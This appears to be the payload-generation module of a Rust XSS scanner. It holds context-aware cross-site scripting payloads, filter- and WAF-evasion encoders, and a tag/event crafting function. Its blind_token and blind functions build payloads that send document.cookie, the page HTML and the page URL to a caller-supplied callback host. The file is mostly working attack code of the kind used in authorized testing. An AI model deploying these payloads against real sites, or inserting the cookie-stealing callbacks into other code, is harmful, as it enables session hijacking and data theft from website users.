//! Payload generation, XSStrike/Dalfox style: context-aware first, generic second.

use crate::context::Context;

/// Unique marker used for reflection checks (kxss-style).
pub const MARKER: &str = "xsshunter7391";
/// Marker + special characters to see which chars survive unencoded.
pub fn probe() -> String {
    format!("{MARKER}<>\"'`")
}

/// Probe with a caller-supplied (random per-scan) marker, so a
/// static/stored occurrence of the fixed marker in the page cannot
/// be mistaken for reflection of this request.
pub fn probe_with(marker: &str) -> String {
    format!("{marker}<>\"'`")
}

/// Payloads tailored to the detected reflection context.
pub fn for_context(ctx: &Context) -> Vec<String> {
    let raw: &[&str] = match ctx {
        Context::Html => &[
            "<script>alert(1)</script>",
            "<svg onload=alert(1)>",
            "<img src=x onerror=alert(1)>",
            "<body onload=alert(1)>",
            "<iframe srcdoc=\"<script>alert(1)</script>\">",
            "<details open ontoggle=alert(1)>",
            "<math><mtext><script>alert(1)</script>",
        ],
        Context::AttributeDouble => &[
            "\"><script>alert(1)</script>",
            "\"><svg onload=alert(1)>",
            "\" onmouseover=\"alert(1)",
            "\" autofocus onfocus=\"alert(1)",
            "\"><img src=x onerror=alert(1)>",
        ],
        Context::AttributeSingle => &[
            "'><script>alert(1)</script>",
            "'><svg onload=alert(1)>",
            "' onmouseover='alert(1)",
            "' autofocus onfocus='alert(1)",
            "'><img src=x onerror=alert(1)>",
        ],
        Context::AttributeUnquoted => &[
            "x onmouseover=alert(1)",
            "x autofocus onfocus=alert(1)",
            "><svg onload=alert(1)>",
            "><script>alert(1)</script>",
        ],
        Context::Script => &[
            "\";alert(1);//",
            "';alert(1);//",
            "</script><svg onload=alert(1)>",
            "`-alert(1)-`",
            "${alert(1)}",
            "\\\";alert(1);//",
        ],
        Context::Comment => &[
            "--><script>alert(1)</script><!--",
            "--><svg onload=alert(1)><!--",
        ],
        Context::UrlAttribute => &[
            "javascript:alert(1)",
            "data:text/html,<script>alert(1)</script>",
            "\"><svg onload=alert(1)>",
        ],
        Context::Css => &["</style><svg onload=alert(1)>", "</style><script>alert(1)</script>"],
        Context::Textarea => &[
            "</textarea><svg onload=alert(1)>",
            "</textarea><script>alert(1)</script>",
            "</textarea><img src=x onerror=alert(1)>",
        ],
        Context::Title => &[
            "</title><svg onload=alert(1)>",
            "</title><script>alert(1)</script>",
            "</title><img src=x onerror=alert(1)>",
        ],
        Context::Xmp => &[
            "</xmp><svg onload=alert(1)>",
            "</xmp><script>alert(1)</script>",
        ],
        Context::Unknown => &[],
    };
    // Context-specific payloads first (most likely to execute from
    // the detected landing), generic second; dedupe preserving
    // order. Alphabetical sorting used to try inert generic tags
    // before the context breakout payload.
    let mut out: Vec<String> = Vec::new();
    for p in raw.iter().map(|s| s.to_string()).chain(generic()) {
        if !out.contains(&p) { out.push(p); }
    }
    out
}

/// Generic payloads tried regardless of context (WAF-bypass variants included).
pub fn generic() -> Vec<String> {
    [
        "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
        "<ScRiPt>alert(1)</ScRiPt>",
        "<svg/onload=alert(1)>",
        "<img src=x onerror=alert`1`>",
        "<a href=\"javas&#x09;cript:alert(1)\">click</a>",
        "<<script>alert(1);//<</script>",
        "<svg><script>alert&#40;1&#41;</script>",
        "\"'><svg onload=alert(1)>",
        "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
        "<details open ontoggle=alert(1)>",
        "<body onpointerover=alert(1)>",
        "<input autofocus onfocus=alert(1)>",
        "<video><source onerror=alert(1)>",
        "<math><mtext></mtext><script>alert(1)</script></math>",
        "{{constructor.constructor('alert(1)')()}}",
        "\"><svg/onload=alert(1)>/*'-alert(1)-'*/",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect()
}

pub const PROBE_CHARS: &[char] = &['<','>','"', '\'', '`','(',')','{','}',';','/','='];
pub const ENCODER_ORDER: &[&str] = &["none","html_entity_numeric","url","case_toggle","unicode_js_escape","double_url","mixed_null"];
pub fn random_marker(n: usize) -> String {
    use std::time::{SystemTime, UNIX_EPOCH};
    let mut x = SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_nanos() as u64).unwrap_or(0x9e3779b97f4a7c15) ^ (std::process::id() as u64).wrapping_mul(0x2545F4914F6CDD1D);
    let chars=b"abcdefghijklmnopqrstuvwxyz0123456789";
    (0..n).map(|_| { x ^= x<<13; x ^= x>>7; x ^= x<<17; chars[(x%36) as usize] as char }).collect()
}
fn pct(s:&str)->String{ s.bytes().map(|b| format!("%{:02X}",b)).collect() }
pub fn encode(name:&str, s:&str)->String{ match name {
    "url"=>pct(s), "double_url"=>pct(&pct(s)),
    "case_toggle"=>s.chars().enumerate().map(|(i,c)| if i%2==0{c.to_ascii_uppercase()}else{c.to_ascii_lowercase()}).collect(),
    "html_entity_numeric"=>s.chars().map(|c| if "<>\"'".contains(c){format!("&#x{:x};",c as u32)}else{c.to_string()}).collect(),
    "unicode_js_escape"=>s.chars().map(|c| if "<>\"'();".contains(c){format!("\\u{:04x}",c as u32)}else{c.to_string()}).collect(),
    "mixed_null"=>s.replace('<',"<\u{0}").replace('>',"\u{0}>"),
    _=>s.to_string(),
}}
/// Advanced blind payloads: tokenised beacon, DOM-snapshot capture, polyglot.
pub fn blind_token(callback:&str, token:&str)->Vec<String>{
    let beacon=format!("{}/{}",callback.trim_end_matches('/'),token);
    vec![
        format!("<script src=\"{beacon}\"></script>"),
        format!("<img src=x onerror=\"fetch('{beacon}')\">"),
        format!("<svg onload=\"fetch('{beacon}')\">"),
        format!("\"><script src=\"{beacon}\"></script>"),
        format!("'><script src=\"{beacon}\"></script>"),
        format!("<script>fetch(\"{beacon}\",{{method:\"POST\",body:JSON.stringify({{html:document.documentElement.outerHTML.slice(0,5000),cookie:document.cookie,url:location.href}})}})</script>"),
        format!("\"></script></style></title></textarea>--><svg onload=\"fetch('{beacon}/polyglot')\">"),
    ]
}

/// Blind XSS payloads that call back to `callback` (e.g. your XSS Hunter / interactsh URL).
/// The callback host is embedded; no payload is sent unless --blind-inject is used.
pub fn blind(callback: &str) -> Vec<String> {
    let cb = callback.trim_end_matches('/');
    vec![
        format!("\"><script src={cb}></script>"),
        format!("<script src={cb}></script>"),
        format!("<img src=x onerror=\"fetch('{cb}?c='+document.cookie)\">"),
        format!("<svg onload=\"fetch('{cb}?u='+location.href)\">"),
        format!("'\"><svg onload=\"import('{cb}')\">"),
        format!("<iframe srcdoc=\"<script src={cb}></script>\">"),
        format!("javascript:fetch('{cb}')"),
    ]
}

/// Expand manual-crafting placeholders: {marker} -> reflection marker,
/// {callback} -> blind callback URL (left as-is if none supplied;
/// callers validate that case and error clearly).
pub fn expand_template(s: &str, callback: Option<&str>) -> String {
    let mut out = s.replace("{marker}", MARKER);
    if let Some(cb) = callback {
        out = out.replace("{callback}", cb.trim_end_matches('/'));
    }
    out
}

/// Named encoders for `payloads --encode`: entity | url | double-url |
/// unicode | case | hex (aliases accepted). None = unknown name.
pub fn encode_named(name: &str, s: &str) -> Option<String> {
    Some(match name.to_ascii_lowercase().as_str() {
        "entity" | "html-entity" | "decimal" => s.chars().map(|c| {
            if "<>\"'`/()".contains(c) { format!("&#{};", c as u32) } else { c.to_string() }
        }).collect(),
        "hex" | "html-hex" => s.chars().map(|c| {
            if "<>\"'`/()".contains(c) { format!("&#x{:x};", c as u32) } else { c.to_string() }
        }).collect(),
        "url" => encode("url", s),
        "double-url" | "double_url" => encode("double_url", s),
        "unicode" | "unicode-js" => encode("unicode_js_escape", s),
        "case" | "case-toggle" => encode("case_toggle", s),
        "none" | "raw" => s.to_string(),
        _ => return None,
    })
}

pub const ENCODE_NAMES: &[&str] = &["entity", "url", "double-url", "unicode", "case", "hex"];

fn default_event(tag: &str) -> &'static str {
    match tag {
        "img" | "video" | "audio" | "source" => "onerror",
        "details" => "ontoggle",
        "input" | "select" | "textarea" => "onfocus",
        "a" => "onclick",
        _ => "onload", // svg, body, iframe, math, ...
    }
}

/// Manual payload crafting: generate variants for a tag/event/attr combo.
/// `attr` is inserted verbatim (e.g. "src=x", "autofocus", "href=#").
/// `js` is the handler body (default alert(1) at the CLI layer).
pub fn craft(tag: &str, event: Option<&str>, attr: Option<&str>, js: &str) -> Vec<String> {
    let tag = tag.to_ascii_lowercase();
    let ev = event.map(|e| e.to_ascii_lowercase())
        .unwrap_or_else(|| default_event(&tag).to_string());
    let a = attr.map(|x| format!(" {}", x.trim())).unwrap_or_default();
    let mut out: Vec<String> = match tag.as_str() {
        "script" => vec![
            format!("<script{a}>{js}</script>"),
            format!("<ScRiPt{a}>{js}</ScRiPt>"),
            format!("<script{a}/src=data:,x>{js}</script>"),
        ],
        "a" => vec![
            format!("<a{a} href=\"javascript:{js}\">click</a>"),
            format!("<a{a} href='javascript:{js}'>click</a>"),
            format!("<a{a} {ev}=\"{js}\">click</a>"),
            format!("<a{a}/{ev}={js}>click</a>"),
        ],
        "iframe" => vec![
            format!("<iframe{a} srcdoc=\"<script>{js}</script>\"></iframe>"),
            format!("<iframe{a} {ev}=\"{js}\"></iframe>"),
            format!("<iframe{a}/{ev}={js}>"),
        ],
        "img" => vec![
            format!("<img{a} src=x {ev}=\"{js}\">"),
            format!("<img{a} src=x {ev}={js}>"),
            format!("<img{a}/src=x/{ev}={js}>"),
            format!("<img{a} src=x {ev}=`{js}`>"),
        ],
        "input" => vec![
            format!("<input{a} autofocus {ev}=\"{js}\">"),
            format!("<input{a} autofocus {ev}={js}>"),
        ],
        "details" => vec![
            format!("<details{a} open {ev}=\"{js}\">x</details>"),
            format!("<details{a} open {ev}={js}>x</details>"),
        ],
        _ => vec![
            format!("<{tag}{a} {ev}=\"{js}\">"),
            format!("<{tag}{a} {ev}={js}>"),
            format!("<{tag}{a}/{ev}={js}>"),
            format!("<{tag}{a} {ev}=`{js}`>"),
        ],
    };
    // Case-mangled variant of the first form (filter evasion)
    if let Some(first) = out.first().cloned() {
        out.push(encode("case_toggle", &first));
    }
    out.sort();
    out.dedup();
    out
}

/// Prefix crafted/custom payloads for the reflection context
/// (quote-breakout for attribute contexts).
pub fn context_prefix(ctx: &Context) -> &'static str {
    match ctx {
        Context::AttributeDouble => "\">",
        Context::AttributeSingle => "'>",
        Context::Comment => "-->",
        Context::Css => "</style>",
        _ => "",
    }
}

#[cfg(test)]
mod craft_tests {
    use super::*;

    #[test]
    fn template_expansion() {
        assert_eq!(expand_template("<svg onload=alert('{marker}')>", None),
            format!("<svg onload=alert('{MARKER}')>"));
        assert_eq!(expand_template("<script src={callback}/x></script>", Some("https://cb.test/")),
            "<script src=https://cb.test/x></script>");
        // no callback: placeholder left for caller to reject
        assert!(expand_template("{callback}", None).contains("{callback}"));
    }

    #[test]
    fn named_encoders() {
        assert_eq!(encode_named("entity", "<svg>").unwrap(), "&#60;svg&#62;");
        assert_eq!(encode_named("hex", "<svg>").unwrap(), "&#x3c;svg&#x3e;");
        assert_eq!(encode_named("url", "<a b>").unwrap(), "%3C%61%20%62%3E");
        assert!(encode_named("double-url", "<").unwrap().starts_with("%25"));
        assert!(encode_named("unicode", "<").unwrap().contains("\\u003c"));
        assert_eq!(encode_named("case", "svg").unwrap(), "SvG");
        assert!(encode_named("bogus", "x").is_none());
    }

    #[test]
    fn craft_variants() {
        let v = craft("svg", None, None, "alert(1)");
        assert!(v.iter().any(|p| p == "<svg onload=\"alert(1)\">"));
        assert!(v.iter().any(|p| p == "<svg/onload=alert(1)>"));
        let v = craft("img", Some("onerror"), Some("alt=x"), "alert(2)");
        assert!(v.iter().any(|p| p.contains("alt=x") && p.contains("onerror")));
        let v = craft("script", None, None, "alert(3)");
        assert!(v.iter().any(|p| p == "<script>alert(3)</script>"));
        assert_eq!(context_prefix(&Context::AttributeDouble), "\">");
    }
}
